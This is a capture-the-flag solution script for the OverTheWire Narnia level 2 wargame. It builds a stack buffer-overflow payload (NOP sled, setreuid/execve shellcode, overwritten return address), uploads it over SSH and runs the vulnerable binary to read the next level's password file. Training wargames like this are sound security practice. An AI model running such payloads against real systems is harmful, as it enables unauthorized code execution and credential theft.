// OverTheWire Narnia level 2 -> 3: strcpy(buf, argv[1]) overflow.
// NX is off and ASLR is off, so a NOP sled + setreuid/execve shellcode in the
// buffer, with the return address pointed back into the sled.
let host = "narnia.labs.overthewire.org"
let port = 2226
let s = ssh_connect(host, "narnia2", "PASSWORD", port)

// setreuid(geteuid(), geteuid()); execve("/bin//sh")
let sc = shellcode("x86", "setreuid_execve")

let sled = fit(hex"90", 88, 0x90)
let payload = flat([sled, sc, "BBBB", p32(0xffffda28)])

write("p.bin", payload)
ssh_upload(s, "p.bin", "/tmp/n2p")
ssh_exec(s, "printf 'cat /etc/narnia_pass/narnia3\\n' > /tmp/n2cmd")

let out = ssh_exec(s, "python3 -c 'import os; os.execv(\"/narnia/narnia2\", [\"/narnia/narnia2\", open(\"/tmp/n2p\",\"rb\").read()])' < /tmp/n2cmd")
print(out.stdout)
if out.stderr != "" then
    print("stderr: " + out.stderr)
end

ssh_close(s)
